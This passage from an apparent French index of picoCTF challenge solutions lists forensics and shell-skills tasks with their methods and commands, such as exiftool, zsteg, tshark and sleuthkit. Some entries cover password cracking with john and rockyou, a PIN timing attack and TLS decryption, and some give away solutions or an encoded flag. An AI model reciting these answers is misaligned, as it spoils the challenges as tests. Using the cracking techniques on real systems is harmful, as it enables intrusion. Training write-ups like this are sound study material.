  - `L'outil `exiftool` décode la structure EXIF/XMP et affiche un tableau `champ : valeur`, ce qui rend`
  - `la valeur immédiatement lisible. Un `strings` noierait le résultat dans le bruit des chunks PNG, et`
  - `sudo apt install libimage-exiftool-perl`
  - `exiftool pico_img.png`
  - `exiftool pico_img.png | grep Artist`
  - `exiftool -Artist pico_img.png`
  - `exiftool -b -Artist pico_img.png # valeur brute, sans le nom du champ`
  - `strings pico_img.png | grep -i -E 'flag|ctf'`
  - `binwalk pico_img.png # archive ou fichier ajouté en fin de fichier`
  - `- **Lire les pixels.** Aucune stéganographie ici : une analyse LSB (`zsteg`) ne donnerait rien, et`

## advanced-potion-making — forensics #205
- Méthode : en-tete PNG + plan LSB
- Énoncé : > Ron just found his own copy of advanced potion making, but its been corrupted by some kind of spell. Help him recover it!

## scrambled-bytes — forensics #206
- Méthode : seed PRNG + inversion de shuffle
- Énoncé : > I sent my secret flag over the wires, but the bytes got all mixed up!

## WPA-ing Out — forensics #237
- Énoncé : > I thought that my password was super-secret, but it turns out that passwords passed over the AIR can be CRACKED, especially if I used the same wireless network password as one in the rockyou.txt credential dump. > Use this '[pcap file](https://challenge-files.cylabacademy.net/library/14d2e2f2da78c

## m00nwalk — forensics #26
- Méthode : sstv (SSTV decoder) sur le wav fourni puis lecture de l'image
- Technique : sstv (SSTV decoder) sur le wav fourni, puis lecture de l'image.
- Énoncé : > fichier du challenge

## Eavesdrop — forensics #264
- Méthode : pcap -> mot de passe -> openssl des3
- Énoncé : > Download this packet capture and find the flag. > - [Download packet capture](https://challenge-files.cylabacademy.net/library/c977944192b56a1ea682a56c80d1b9622b72b63a3750b24b7a597d9726edbc9d/capture.flag.pcap)
  - `Méthode : **pcap -> mot de passe -> openssl des3**.`

## Enhance! — forensics #265
- Méthode : svg-tspan
- Énoncé : > Download this image file and find the flag.

## File types — forensics #268
- Méthode : chaîne de 10 formats imbriques
- Énoncé : > This file was found among some files marked confidential but my pdf reader > cannot read it, maybe yours can. > You can download the file from [here](https://challenge-files.cylabacademy.net/library/e8f3b5ee39989674877ad03f9ae7fc66f073d82fa2e4a0a8acdaf4b3e62154cb/Flag.pdf).

## Investigative Reversing 1 — forensics #27
- Méthode : multi-artifact split
- Énoncé : > A binary and three images.

## 279 — Lookey here — forensics #279
- Énoncé : « Des attaquants ont caché des informations dans une très grande masse de données par le passé, et ils le font peut-être encore. » L'archive fournie contient un unique fichier texte volumineux (`anthem.flag.txt`), présenté comme un long texte narratif.
  - `strings -n 8 anthem.flag.txt | grep -i pico`

## m00nwalk2 — forensics #28
- Méthode : SSTV + indice 'plain sight' -> le flag est dans les metadonnees/le texte en clair
- Technique : SSTV + indice 'plain sight' -> le flag est dans les metadonnees/le texte en clair.
- Énoncé : > fichier du challenge

## Opération Oni — forensics #284
- Méthode : clé SSH dans l'image disque
- Énoncé : > Download this disk image, find the key and log into the remote machine. > > Note: if you are using the webshell, download and extract the disk image into > `/tmp` not your home directory.
  - `> Note: if you are using the webshell, download and extract the disk image into`
  - `Méthode : **clé SSH dans l'image disque**.`

## Opération Orchid — forensics #285
- Méthode : sleuthkit + openssl aes256
- Énoncé : > Download this disk image and find the flag. > > Note: if you are using the webshell, download and extract the disk image into > `/tmp` not your home directory. > - [Download compressed disk image](https://challenge-files.cylabacademy.net/library/bb0cb9b59f754a578fdcff72400d49394fe4399b5bf0d34f650c
  - `> Note: if you are using the webshell, download and extract the disk image into`
  - `Méthode : **sleuthkit + openssl aes256**.`

## 286 — Packets Primer — forensics #286
- Énoncé : « Téléchargez le fichier de capture réseau et utilisez un logiciel d'analyse de paquets pour trouver le flag. » Le fichier fourni est un `.pcap` de quelques kilo-octets.
  - `2. Le bruit d'espaces est un anti-`strings` volontaire ; la parade est de reconstruire le flux, puis de supprimer les espaces.`
  - `tshark -r capture.pcap -q -z follow,tcp,ascii,0`
  - `tshark -r capture.pcap -T fields -e tcp.stream | sort -u`
  - `strings -n 4 capture.pcap | tr -d ' ' | grep -oE "[A-Za-z0-9_]*\{[^}]*\}"`
  - `- **Se fier à `strings` sur une capture fragmentée** : les morceaux apparaissent dans l'ordre du fichier, pas dans l'ordre du flux.`

## 290 — Redaction gone wrong — forensics #290
- Énoncé : « Maintenant vous ne me voyez plus. » Un rapport PDF (`Financial_Report_for_ABC_Labs.pdf`) contient des données sensibles, dont certaines ont été **caviardées correctement** et d'autres non. Il faut retrouver la clé qui n'a pas été masquée proprement.
  - `python3 -c "import fitz; print(''.join(p.get_text() for p in fitz.open('Financial_Report_for_ABC_Labs.pdf')))"`
  - `- `strings` sur le PDF, efficace seulement si les objets de texte ne sont pas compressés.`
  - `- **`strings` seul** : les flux de contenu PDF sont souvent compressés en Flate, donc `strings` ne montre rien. `pdftotext` décompresse.`

## SideChannel — forensics #298
- Méthode : attaque temporelle sur un PIN a 8 chiffres
- Énoncé : > nc xebec.cylabacademy.net 48223
  - `> nc xebec.cylabacademy.net 48223`

## shark on wire 1 — forensics #30
- Méthode : payloads UDP groupes par destination
- Technique : payloads UDP groupes par destination.
- Énoncé : > We found this [packet capture](https://challenge-files.cylabacademy.net/library/e64f2c2aaf9bf531af7be1787c1407c47a4cc7b57f251d5108a1151e9721a2d6/shark-on-wire-1-capture.pcap). Recover the flag.

## Sleuthkit Apprentice — forensics #300
- Méthode : icat sur inode UTF-16
- Énoncé : > Download this disk image and find the flag. > > Note: if you are using the webshell, download and extract the disk image into > `/tmp` not your home directory. > - [Download compressed disk image](https://challenge-files.cylabacademy.net/library/699d021acdedf3ce7c6944b6f3e16046a82b3a1f7ee2e7971613
  - `> Note: if you are using the webshell, download and extract the disk image into`

## Sleuthkit 301 — forensics #301
- Énoncé : > Download the disk image and use `mmls` on it to find the size of the Linux > partition. Connect to the remote checker service to check your answer and get > the flag. > > Note: if you are using the webshell, download and extract the disk image into > `/tmp` not your home directory. > > [Download d
  - `> Note: if you are using the webshell, download and extract the disk image into`

## 305 — St3g0 — forensics #305
- Énoncé : « Téléchargez l'image et trouvez le flag. » Le fichier fourni s'appelle `pico.flag.png` et affiche une image anodine comportant le texte « PICO » — aucun flag visible à l'œil.
  - `Rappel de la notation des combinaisons `zsteg` : `bX,canaux,bit,ordre`.`
  - `zsteg -a -v pico.flag.png`
  - `zsteg -E "b1,rgb,lsb,xy" pico.flag.png`

## Torrent Analyze — forensics #311
- Méthode : DHT seule partie en clair : info_hash dominant -> nom du torrent
- Énoncé : > torrent.pcap (64 Mo, pcapng)

## WebNet0 — forensics #32
- Méthode : TLS RSA decrypte (ssldump)
- Technique : TLS RSA decrypte (ssldump).
- Énoncé : > We found this [packet capture](https://challenge-files.cylabacademy.net/library/2d15538465c5948f0f0626d0cdd271f74363c00aa99d694730fe98331946ab88/webnet0-capture.pcap) and [key](https://challenge-files.cylabacademy.net/library/2d15538465c5948f0f0626d0cdd271f74363c00aa99d694730fe98331946ab88/picopic

## FindAndOpen — forensics #348
- Méthode : pcap -> base64 partiel -> mot de passe zip
- Énoncé : > Someone might have hidden the password in the trace file. > Find the key to unlock [this file](https://challenge-files.cylabacademy.net/library/db0ed8ae315a98a99df76de2bc96c527f6cb36c0ab7497bf10e951576343d560/flag.zip). [This tracefile](https://challenge-files.cylabacademy.net/library/db0ed8ae315a
  - `Méthode : **pcap -> base64 partiel -> mot de passe zip**.`

## 350 — hideme — forensics #350
- Technique : « fichier dans le fichier » (polyglotte PNG+ZIP). Le décodeur PNG ignore tout ce qui suit le chunk `IEND`, tandis qu'un décompresseur ZIP retrouve son archive par l'enregistrement de fin de répertoire central, situé à la fin du fichier. Les deux lecteurs peuvent donc coexister sur les mêmes octets.
- Énoncé : « Chaque fichier obtient un flag. L'analyste SOC a vu une image être envoyée et renvoyée entre deux personnes. En l'examinant, il s'est rendu compte qu'il y avait plus que ce que l'œil perçoit. »
  - `1. **Métadonnées** — `exiftool` signale `Warning: [minor] Trailer data after PNG IEND chunk` : il y a des données après la fin officielle du PNG.`
  - `2. **Chaînes** — `strings -n 8` fait apparaître des chemins `secret/` et `secret/flag.png`, signature d'une archive ZIP concaténée.`
  - `3. **Signatures** — `binwalk` confirme une archive ZIP à l'offset `0x9B3B`, contenant deux entrées : le dossier `secret/` et `secret/flag.png`.`
  - `Le warning d'`exiftool` est la clé du raisonnement : un PNG légitime se termine par un chunk `IEND` et rien d'autre. Toute donnée résiduelle après ce chunk est un conteneur ajouté.`
  - `exiftool flag.png`
  - `strings -n 8 flag.png | grep secret`
  - `binwalk flag.png`
  - `binwalk -e flag.png`
  - `Le fichier extrait `secret/flag.png` est une image affichant le flag en clair : il faut l'**ouvrir**, pas la passer à `strings` (le texte est dessiné dans les pixels).`
  - `On garde aussi le dossier d'extraction : si la première image ne montre rien, il peut contenir d'autres sorties produites par `binwalk` au même offset.`

## Invisible WORDs — forensics #354
- Méthode : ZIP cache dans un BMP (2 octets sur 4)

## MSB — forensics #359
- Méthode : stegano dans les MSB des canaux RGB
- Énoncé : > This image passes LSB statistical analysis, but we can't help but think there > must be something to the visual artifacts present in this image... > Download the image [here](https://challenge-files.cylabacademy.net/library/b47c6e61d0dbb00a5e3a35f7d14836fff2863cd3f4c14057fe1bbc48c2d2fee9/Ninja-and

## investigation_encoded_2 — forensics #36
- Méthode : code Huffman maison : secret 71 o + indexTable (bornes de bits par symbole)
- Énoncé : > no_auth_mistery + investigation-encoded-2-output (56 octets)

## 362 — PcapPoisoning — forensics #362
- Énoncé : « Et si on jouait à cache-cache ? Téléchargez ce fichier et trouvez le flag. » Le fichier fourni est `trace.pcap`.
  - `- **Wireshark** : filtre d'affichage `tcp.payload contains "pico"` ; un seul paquet remonte (le paquet n°507) et le flag apparaît dans la colonne ASCII du volet « Packet bytes ».`
  - `strings -n 6 trace.pcap | grep -i pico`
  - `tshark -r trace.pcap -Y "tcp.payload contains \"pico\"" -T fields -e frame.number -e tcp.payload`
  - `echo "<hex>" | xxd -r -p`
  - `- **Chercher un empoisonnement** : le nom est un leurre ; il n'y a pas d'injection ARP ou DNS à exploiter.`
  - `- **`strings` sans `-n`** : la longueur minimale par défaut peut noyer la valeur dans du bruit ; on ajuste le seuil.`
  - `- **Filtre `contains` sur le payload** : il ne matche que dans un seul segment ; un flag fragmenté exige `Follow → TCP Stream`.`
  - `- **Confondre charge utile et en-tête** : le filtre porte sur `tcp.payload` ; `tcp contains` cherche dans tout le segment, en-têtes compris.`

## UnforgottenBits — forensics #383
- Méthode : steghide (mot de passe LoL) + AES-256-CBC avec sel/clé/IV spécifiques
- Énoncé : > disk.flag.img (1 Go) + 4 BMP de la galerie

## CanYouSee — forensics #408
- Énoncé : > How about some hide and seek? > > Download this file [here](https://challenge-files.cylabacademy.net/library/26d33b97d1745fc99c1cf94e3783a3dc963b8b667ca6960ebfce48aa9909251c/unknown.zip).
  - ``exiftool` : le champ XMP **Attribution URL** contient du base64 → décodé.`

## Dear Diary — forensics #413
- Méthode : 14 occurrences du nom innocuous-file.txt -> fragments dans les entrées de repertoire
- Énoncé : > disk.flag.img (1 Go, MBR 3 partitions)

## endianness-v2 — forensics #415
- Méthode : inversion d'endianness par blocs de 4
- Énoncé : > Here's a file that was recovered from a 32-bits system that organized the bytes a weird way. We're not even sure what type of file it is. > > Download it [here](https://challenge-files.cylabacademy.net/library/ebae1a8eea898c65df654ff8bb94e453e58f8892538546ad9b4aa71e279c2b8d/challengefile) and see 

## WebNet1 — forensics #42
- Méthode : TLS RSA decrypte (ssldump) + extraction JPEG
- Énoncé : > We found this [packet capture](https://challenge-files.cylabacademy.net/library/afb7599dd63cad30a04eb98d0e4057608120371eb3e8943b632505e32c8b622c/webnet1-capture.pcap) and [key](https://challenge-files.cylabacademy.net/library/afb7599dd63cad30a04eb98d0e4057608120371eb3e8943b632505e32c8b622c/picopic

## Mob psycho — forensics #420
- Méthode : unzip APK + hex
- Énoncé : > Can you handle APKs? > > Download the android apk [here](https://challenge-files.cylabacademy.net/library/1a512a3cd1665abd303e0ce89b954eb939e750f97b7e6ec2f176efddebbe9e86/mobpsycho.apk).

## Secret of the Polyglot — forensics #423
- Énoncé : > The Network Operations Center (NOC) of your local institution picked up a > suspicious file, they're getting conflicting information on what type of file > it is. They've brought you in as an external expert to examine the file. Can > you extract all the information from this strange file? > > Dow

## Blast from the past — forensics #432
- Méthode : patch binaire des 7 tags EXIF à l'epoque Unix
- Énoncé : > original.jpg + 2 services nc
  - `> original.jpg + 2 services nc`

## Glory of the Garden — forensics #44
- Énoncé : > This file contains more than it seems. > Get the flag from [garden.jpg](https://challenge-files.cylabacademy.net/library/3c60c5a7f7a8067606c51d4b4b3c7913fae709b11e2f2c7adbc0a0b4cda452ff/garden.jpg).
  - ``strings -n 8` sur `garden.jpg` : le flag est en clair après les données JPEG.`

## Scan Surprise — forensics #444
- Énoncé : > I've gotten bored of handing out flags as text. Wouldn't it be cool if they were an image instead? > > You can download the challenge files here: > > - [challenge.zip](https://challenge-files.cylabacademy.net/library/55c0e897129786cdc2c3f7c8f08e346866d9c187f20adf8b2f22a0ed2fe76e37/challenge.zip)

## Verify — forensics #450
- Méthode : ssh + sha256 + decrypt.sh
- Technique : ssh + sha256 + decrypt.sh.
- Énoncé : > People keep trying to trick my players with imitation flags. I want to make sure they get the real thing! I'm going to provide the SHA-256 hash and a decrypt script to help you know that my flags are legitimate.
  - `Méthode : **ssh + sha256 + decrypt.sh**.`
  - `Technique : ssh + sha256 + decrypt.sh.`

## Bitlocker-1 — forensics #453
- Méthode : BitLocker : cassage du mot de passe (john+rockyou) puis cryptsetup bitlk
- Énoncé : > bitlocker-1.dd (100 Mo)
  - `Méthode : **BitLocker : cassage du mot de passe (john+rockyou) puis cryptsetup bitlk**.`

## Bitlocker-2 — forensics #454
- Méthode : contenu déchiffre present en clair dans le dump RAM (volume monte)
- Énoncé : > bitlocker-2.dd (199 Mo) + memdump.mem.gz (2 Go)

## Event-Viewing — forensics #456
- Méthode : evtx : fragments base64 dans 3 evenements
  - `Méthode : **evtx : fragments base64 dans 3 evenements**.`

## 459 — Ph4nt0m 1ntrud3r — forensics #459
- Énoncé : Un « fantôme numérique » a exfiltré des données via un petit fichier de capture réseau (`myNetworkTraffic.pcap`). Il faut remettre les paquets dans l'ordre chronologique, réassembler les blobs Base64 de l'attaquant et les décoder pour révéler le message volé.
  - `tshark -r myNetworkTraffic.pcap -Y tcp -T fields -e frame.number -e frame.time_epoch -e tcp.payload`
  - `Les charges utiles sont de **petites chaînes ASCII Base64 terminées par `==`** : l'attaquant a découpé et encodé le message. Deux pièges :`
  - `tshark -r myNetworkTraffic.pcap -Y 'tcp.len > 0' -T fields -e frame.number -e frame.time_epoch -e tcp.payload \`
  - `base64 -d blobs.b64`
  - `En Python, on décode fragment par fragment pour éviter le même écueil :`
  - `import base64, re`
  - `print(base64.b64decode(m.group()).decode(), end='')`
  - `- **Perdre les fins de ligne** : `tr -d '\n'` doit s'appliquer avant `xxd -r -p`, pas après.`

## RED — forensics #460
- Énoncé : > RED, RED, RED, RED > Download the image: [red.png](https://challenge-files.cylabacademy.net/library/fefcf06050d98347e1585e5cb9f2940967f82e0b89c591966473c752de9f3aba/red.png)
  - ``zsteg -a red.png` : la couche `b1,rgba,lsb` contient du base64 → décodé.`
  - `Le LSB peut cacher du base64 : toujours décoder ce qu'on trouve.`

## investigation_encoded_1 — forensics #47
- Méthode : code Huffman maison : matrix (longueur, offset) + pool secret
- Énoncé : > mystery (ELF 64 bits non strippe) + image01 (23 octets)

## flags are stepic — forensics #481
- Méthode : steganographie avec l'outil stepic
- Énoncé : > A group of underground hackers might be using this legit site to communicate. Use your forensic techniques to uncover their message

## DISKO 1 — forensics #505
- Énoncé : > Can you find the flag in this disk image? > > Download the disk image [here](https://challenge-files.cylabacademy.net/library/dccdae2c264a78f31f0eb8d86c0f8fcbaccf0b0d9e775e97b08da044c05b2277/disko-1.dd.gz).
  - `Image disque gzip : `gunzip` puis `strings` sur le `.dd` — le flag est une chaîne en clair.`
  - `Sur une image disque, `strings` avant tout outil lourd.`

## DISKO 2 — forensics #506
- Méthode : partition Linux vs leurres FAT32
- Énoncé : > Can you find the flag in this disk image? > The right one is Linux! One wrong step and its all gone! > Download the disk image [here](https://challenge-files.cylabacademy.net/library/8ab9d410ce0403ed59f601f295f649ead92bfbf5deeb729832d2574db8d52d94/disko-2.dd.gz).

## DISKO 3 — forensics #507
- Méthode : FAT32 + flag.gz
- Énoncé : > Can you find the flag in this disk image? > This time, its not as plain as you think it is! > Download the disk image [here](https://challenge-files.cylabacademy.net/library/b1a9c5934b8dd54058ed2cd9d58d057b0e43762f08e5fd32e04a9574fefd5939/disko-3.dd.gz).

## WhitePages — forensics #51
- Méthode : stegano par espaces Unicode
- Énoncé : > I stopped using YellowPages and moved onto WhitePages... but [the page they gave me](https://challenge-files.cylabacademy.net/library/164023ae7e53a7b325e50a82f7cd942427fd0f38084d555c162501500fc475c3/whitepages.txt) is all blank!

## Corrupted file — forensics #519
- Énoncé : > This file seems broken... or is it? Maybe a couple of bytes could make all the difference. Can you figure out how to bring it back to life? > Download the file [here](https://challenge-files.cylabacademy.net/library/217bef66dcb5fd0797e1c0f064b705a73600a8be2e1ebadeab51df5be013109d/file).

## 52 — extensions — forensics #52
- Énoncé : Un fichier nommé `flag.txt` est fourni avec la remarque « This is a really weird text file TXT? ». Les indices demandent comment un système d'exploitation reconnaît un type de fichier et rappellent que la réponse n'est pas seulement l'extension.
  - `xxd flag.txt | head -2`
  - ``zsteg` ou `steghide` serait une fausse piste.`

## Flag in Flame — forensics #523
  - ``logs.txt` = un PNG en base64. Décodé (896×1152) puis OCR : l'image contient une chaîne **hexadécimale** → `bytes.fromhex()`.`

## Hidden in plainsight — forensics #524
- Énoncé : > You’re given a seemingly ordinary JPG image. Something is tucked away out of sight inside the file. Your task is to discover the hidden payload and extract the flag. > Download the jpg image [here](https://challenge-files.cylabacademy.net/library/714093cf55b6f82d117c53a2a1d44f4956e0ccc7655b1fe2efe
  - `> You’re given a seemingly ordinary JPG image. Something is tucked away out of sight inside the file. Your task is to discover the hidden payload and extract the flag.`
  - `Le commentaire EXIF contient `c3RlZ2hpZGU6…` → base64 → `steghide:cEF6endvcmQ=` → base64 → mot de passe `pAzzword` → `steghide extract` donne le flag.`

## c0rrupt — forensics #53
- Méthode : reparation manuelle d'un PNG
- Énoncé : > We found this [file](https://challenge-files.cylabacademy.net/library/8388ecc430588d15064755583476bec46e23d42a6d8de6e8995c19e40f2e4c58/c0rrupt-mystery). Recover the flag.

## Riddle Registry — forensics #530
- Méthode : metadonnees PDF en base64
- Énoncé : > Hi, intrepid investigator! 📄🔍 You've stumbled upon a peculiar PDF filled with what seems like nothing more than garbled nonsense. But beware! Not everything is as it appears. Amidst the chaos lies a hidden treasure—an elusive flag waiting to be uncovered. > Find the PDF file here [Hidden Confident
  - `Méthode : **metadonnees PDF en base64**.`
  - `Le PDF contient des metadonnees dont le champ **Author** est en base64 : `YWNhZGVteXtwdXp6bDNkX20zdGFkYXRhX2YwdW5kIV8zY2M3Y2VhOX0=`. Un decodage donne le flag.`

## Investigative Reversing 4 — forensics #54
- Méthode : LSB après 2019 octets, pas de 12 octets, 10 caractères par image, morceaux en ordre inverse
- Énoncé : > investigative-reversing-4-mystery + Item01..05_cp.bmp

## B1g_Mac — forensics #56
- Méthode : flag cachee dans les bits faibles des timestamps NTFS des champs extra ZIP
- Énoncé : > https://challenge-files.cylabacademy.net/library/.../b1g_mac.zip

## Binary Digits — forensics #698
- Énoncé : > This file doesn't look like much... just a bunch of 1s and 0s. But maybe it's not just random noise. Can you recover anything meaningful from this? > Download the file [here](https://challenge-files.cylabacademy.net/library/fa557c211c0530127695e5c025ad525fb44b6d41809745cba5f13db15f2a41fe/digits.bi

## Investigative Reversing 0 — forensics #70
- Méthode : append transform
- Énoncé : > We recovered a binary and an image. There should be a flag somewhere.

## DISKO 4 — forensics #704
- Méthode : fichier supprime dans FAT32
- Énoncé : > Can you find the flag in this disk image? > This time I deleted the file! Let see you get it now! > Download the disk image [here](https://challenge-files.cylabacademy.net/library/73410159cc8aafa59ec856dcc13ab8b30a50f6827eef6627d3e346bbd3c0085a/disko-4.dd.gz).

## Forensics Git 0 — forensics #705
- Méthode : objets git decompresses (message de commit)
- Énoncé : > Can you find the flag in this disk image? > Download the disk image [here](https://challenge-files.cylabacademy.net/library/196e14a6a341661d834481bd0dc0c3cd353048d481c003e83b3e62acd05146dc/disk.img.gz).
  - `Méthode : **objets git decompresses (message de commit)**.`

## Forensics Git 1 — forensics #706
- Méthode : objet git supprime (historique)
- Énoncé : > Can you find the flag in this disk image? > Download the disk image [here](https://challenge-files.cylabacademy.net/library/22372364d5a8dba279cfb716a43ec5352035919f816bcba4bb20fc30297c938c/disk.img.gz).
  - `Méthode : **objet git supprime (historique)**.`

## Forensics Git 2 — forensics #707
- Méthode : objets git decompresses
- Énoncé : > The agents interrupted the perpetrator's disk deletion routine. Can you recover > this git repo? > Download the disk image [here](https://challenge-files.cylabacademy.net/library/3a43e336226c70fa1460010185a75eb66bc11c41594c75e9eb5122f1b91b7b22/disk.img.gz).
  - `> this git repo?`
  - `Méthode : **objets git decompresses**.`

## 714 — Rogue Tower — forensics #714
- Énoncé : « A suspicious cell tower has been detected. »
  - `tshark -r rogue_tower.pcap -q -z io,phs`
  - `tshark -r rogue_tower.pcap -Y 'http' -T fields -e http.host -e http.request.method | head`
  - `Le flag est découpé en morceaux, chaque morceau étant encodé en base64 puis placé dans le **corps`
  - `d'une requête `POST`** distincte. Le tout est chiffré par XOR avec une clé dérivée de l'IMSI : les`
  - `- il faut **remettre les segments dans l'ordre des requêtes** avant de décoder, sinon le base64 est`
  - `- il faut retrouver la clé XOR, qui n'est pas transmise telle quelle mais déductible de l'IMSI.`
  - `tshark -r rogue_tower.pcap -Y http -T fields \`
  - `tshark -r rogue_tower.pcap -Y 'http.user_agent contains "IMSI"' -T fields -e http.user_agent`
  - `tshark -r rogue_tower.pcap -Y 'udp.port == 55000' -V | grep -E 'PLMN|CELL'`
  - `tshark -r rogue_tower.pcap -Y 'http.request.method == "POST"' \`

## 720 — Timeline 0 — forensics #720
- Énoncé : « Can you find the flag in this disk image? Wrap what you find in the picoCTF flag format. »
  - `**base64**. Il n'y a pas d'accolades : le fichier contient le corps du flag, pas le flag complet.`
  - `cat bcab | base64 -d ; echo`
  - `- **Oublier le `base64 -d`** : le fichier extrait ressemble à du texte aléatoire, on peut croire à un`
  - `faux positif avant de reconnaître l'alphabet base64 (et le `=` de padding absent, car le corps`

## Timeline 1 — forensics #721
- Méthode : bodyfile fls -m + filtre taille/timestamps -> /etc/chat, base64
- Énoncé : > timeline-1-partition4.img.gz (image ext4, 489 Mo decompres)
  - `Méthode : **bodyfile fls -m + filtre taille/timestamps -> /etc/chat, base64**.`

## 74 — What Lies Within — forensics #74
- Énoncé : Une image `buildings.png` est fournie avec la phrase « There's something in the building. Can you retrieve the flag? ». L'indice signale que des données sont encodées quelque part et qu'un décodeur peut suffire.
  - `- sur un **PNG**, les outils de référence sont `zsteg` et `stegsolve`, car le LSB survit à la`
  - ``zsteg` teste systématiquement les combinaisons canal / ordre de bits / disposition et affiche le`
  - `exiftool buildings.png`
  - `zsteg buildings.png`
  - `zsteg -E 'b1,rgb,lsb,xy' buildings.png | head -c 200`
  - `zsteg -a buildings.png # toutes les combinaisons`
  - `binwalk buildings.png # donnée ajoutée en fin de fichier`
  - `- **Mode d'extraction.** `zsteg` sans option essaie les variantes les plus courantes, mais certaines`
  - `- **Faux positifs.** `zsteg -a` affiche des dizaines de lignes ; seule une chaîne complète et`

## like1000 — forensics #81
- Méthode : 1000 tars imbriques -> image
- Énoncé : > This [.tar file](https://challenge-files.cylabacademy.net/library/0fcc092f4e3d0027bc89f6de85e2b750462dca0a96c5643e38e5825e2da1c3d2/1000.tar) got tarred a lot.

## Investigative Reversing 3 — forensics #83
- Méthode : LSB après 723 octets, pas de 9 octets par caractère (mesure par double exécution)
- Énoncé : > investigative-reversing-3-mystery + investigative-reversing-3-encoded.bmp

## shark on wire 2 — forensics #84
- Méthode : flag encode dans les ports source UDP (5000 + code ASCII)
- Énoncé : > shark-on-wire-2-capture.pcap

## Pitter, Patter, Platters — forensics #87
- Méthode : flag dans le slack space, encode UTF-16LE et inverse
- Énoncé : > suspicious.dd.sda1 (32 Mo, ext3)

## Obedient Cat — general-skills #147
- Énoncé : > This file has a flag in plain sight (aka "in-the-clear").
  - `- Le ROT13 et le base64 sont des **encodages**, pas du chiffrement : ils se décodent en une ligne.`

## mus1c — general-skills #15
- Méthode : programme Rockstar -> ASCII
- Énoncé : > I wrote you a [song](https://challenge-files.cylabacademy.net/library/d67c9614df4e4d89b88fd6b36560c74a0644cd3ecc3b9c82af762568eb7c875d/mus1c-lyrics.txt). Put it in the <REDACTED> flag format.

## Nice netcat... — general-skills #156
- Énoncé : > There is a nice program that you can talk to by using this command in a shell: `$ nc chatelaine.cylabacademy.net 47552`, but it doesn't speak English...
  - `> There is a nice program that you can talk to by using this command in a shell: `$ nc chatelaine.cylabacademy.net 47552`, but it doesn't speak English...`
  - `Connexion `nc`, le service envoie 39 nombres. Conversion ASCII (`chr(n)` pour chaque valeur) → le flag apparaît. Premier nombre 97 = 'a'.`

## Static ain't always noise — general-skills #163
- Énoncé : > Can you look at the data in this binary? The bash script might help! > [static](https://challenge-files.cylabacademy.net/library/62b13fdfc80476be04e35a972b82367cf77538d9327931635d3bb6283a40f86c/static), [ltdis.sh](https://challenge-files.cylabacademy.net/library/62b13fdfc80476be04e35a972b82367cf77
  - `Binaire `static` + script `ltdis.sh` : `strings` sur le binaire remonte le flag.`

## Python Wrangling — general-skills #166
- Méthode : exécution de script + mot de passe
  - `> Python scripts are invoked kind of like programs in the Terminal...`

## Wave a flag — general-skills #170
- Énoncé : > Can you invoke help flags for a tool or binary? This program has extraordinarily helpful information...
  - `Binaire ELF téléchargé, `chmod +x`, puis recherche du flag dans la sortie (`--help`). Le flag est imprimé par le programme.`
  - `- Le ROT13 et le base64 sont des **encodages**, pas du chiffrement : ils se décodent en une ligne.`

## Tab, Tab, Attack — general-skills #176
- Énoncé : > Using tab-complete, navigate through the filesystem to find the flag.
  - `- Le ROT13 et le base64 sont des **encodages**, pas du chiffrement : ils se décodent en une ligne.`

## 189 — Magikarp Ground Mission — general-skills #189
- Énoncé : « Do you know how to move between directories and read files in the shell? Start the container, ssh to it, and then ls once connected to begin. »
  - `« Do you know how to move between directories and read files in the shell? Start the container, ssh to it, and then ls once connected to begin. »`
  - `Le port SSH n'est pas le 22 : la plateforme attribue un port haut, et la connexion échoue en `Connection refused` si on l'omet.`
  - `ssh ctf-player@venus.picoctf.net -p 50713`
  - `- **Port SSH** : sans `-p`, on tape sur le 22 du conteneur et la connexion est refusée.`

## Lets Warm Up — general-skills #22
- Énoncé : > If I told you a word started with 0x70 in hexadecimal, what would it start with in ASCII?

## Codebook — general-skills #238
- Méthode : code.py + codebook.txt
- Énoncé : > Run the Python script `code.py` in the same directory as `codebook.txt`. > - [Download code.py](https://challenge-files.cylabacademy.net/library/8734bd5ef924fd625fb3885845b5ad980f92f7afc51f1ec53a7c69d7b31f615c/code.py) > - [Download codebook.txt](https://challenge-files.cylabacademy.net/library/87
  - `> Run the Python script `code.py` in the same directory as `codebook.txt`.`

## convertme.py — general-skills #239
- Énoncé : > Run the Python script and convert the given number from decimal to binary to > get the flag. > [Download Python script](https://challenge-files.cylabacademy.net/library/d507213597114cdf0943d7f7c585eab624e16586a7cdcb88229fd24c143128a1/convertme.py)
  - `> Run the Python script and convert the given number from decimal to binary to`
  - `> [Download Python script](https://challenge-files.cylabacademy.net/library/d507213597114cdf0943d7f7c585eab624e16586a7cdcb88229fd24c143128a1/convertme.py)`

## 240 — fixme1.py — general-skills #240
- Énoncé : Un script `fixme1.py` est fourni avec la consigne « Fix the syntax error in this Python script to print the flag ». Les indices précisent que l'indentation est significative en Python, rappellent `nano` pour éditer depuis le webshell et indiquent que la fonction `str_xor` n'a pas besoin d'être inver
  - `python3 fixme1.py`
  - `Depuis le webshell, `nano` est disponible :`
  - `On sauvegarde avec `Ctrl+O`, `Entrée`, puis `Ctrl+X` : sur un webshell, quitter sans écrire est l'erreur classique.`
  - `- **Casser le XOR** : les indices disent explicitement de ne pas inverser `str_xor` ; le script calcule déjà le flag.`
  - `- **Mélanger tabulations et espaces** : Python 3 refuse l'incohérence (`TabError`) ; on reprend le style d'indentation du fichier.`
  - `- **Éditer sans sauvegarder** : dans `nano` sur un webshell, on quitte souvent avec `Ctrl+X` sans confirmer l'écriture.`

## 241 — fixme2.py — general-skills #241
- Énoncé : Un second script `fixme2.py` est fourni, toujours avec la consigne « Fix the syntax error in this Python script to print the flag ». L'indice décisif demande si l'égalité et l'affectation utilisent le même symbole.
  - `Python distingue deux opérateurs :`
  - `python3 fixme2.py`
  - `La commande isole directement la ligne 22 et évite de parcourir le script dans le webshell.`
  - `- **Remplacer `=` par `:=`** : le walrus est accepté par Python 3.8+ mais change la sémantique (il affecte puis évalue), ce n'est pas ce que le script attend.`

## Glitch Cat — general-skills #242
- Méthode : eval de l'expression Python
- Énoncé : > Our flag printing service has started glitching!
  - `Méthode : **eval de l'expression Python**.`

## HashingJobApp — general-skills #243
- Méthode : service reseau : md5 interactif
- Énoncé : > If you want to hash with the best, beat this test!
  - `> If you want to hash with the best, beat this test!`

## PW Crack 1 — general-skills #245
- Énoncé : > Can you crack the password to get the flag? > Download the password checker [here](https://challenge-files.cylabacademy.net/library/8bd8366ce732391ec41228eae748ee97bdcbba4e83438e196e6d8b4ecda2c224/level1.py) and you'll > need the encrypted [flag](https://challenge-files.cylabacademy.net/library/8b

## PW Crack 2 — general-skills #246
